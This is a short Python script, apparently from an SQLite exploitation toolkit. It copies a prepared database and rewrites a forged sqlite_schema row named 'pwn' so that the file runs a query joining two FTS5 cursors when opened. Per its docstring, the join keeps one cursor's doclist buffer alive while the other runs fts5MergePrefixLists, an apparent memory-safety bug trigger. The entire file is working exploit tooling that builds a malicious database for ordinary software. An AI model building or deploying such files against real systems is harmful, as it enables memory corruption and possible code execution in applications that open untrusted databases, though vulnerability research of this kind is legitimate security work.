#!/usr/bin/env python3
"""Build a two-FTS5-cursor variant from a q7-style *_vac.db.

Copies <src> to <dst> and replaces the SQL of the forged sqlite_schema row
(type='table', name='pwn') by a query that opens two FTS5 cursors on the same
table (a join), so that cursor x's doclist (Fts5Data pData) stays alive while
cursor y runs fts5MergePrefixLists.

Usage: make_join_db.py <src_vac.db> <dst.db> [sql]
Default sql:
  CREATE TABLE IF NOT EXISTS pwn AS
    SELECT count(*) FROM ft('a*') AS x, ft('a*') AS y
"""
import shutil
import sqlite3
import sys

src, dst = sys.argv[1], sys.argv[2]
sql = sys.argv[3] if len(sys.argv) > 3 else (
    "CREATE TABLE IF NOT EXISTS pwn AS "
    "SELECT count(*) FROM ft('a*') AS x, ft('a*') AS y"
)
shutil.copyfile(src, dst)
con = sqlite3.connect(dst)
con.execute("PRAGMA writable_schema=ON")
cur = con.execute(
    "UPDATE sqlite_schema SET sql=? WHERE type='table' AND name='pwn'", (sql,)
)
con.commit()
if cur.rowcount != 1:
    raise SystemExit("expected exactly one forged pwn row, got %d" % cur.rowcount)
print(dst, "->", sql)
con.close()
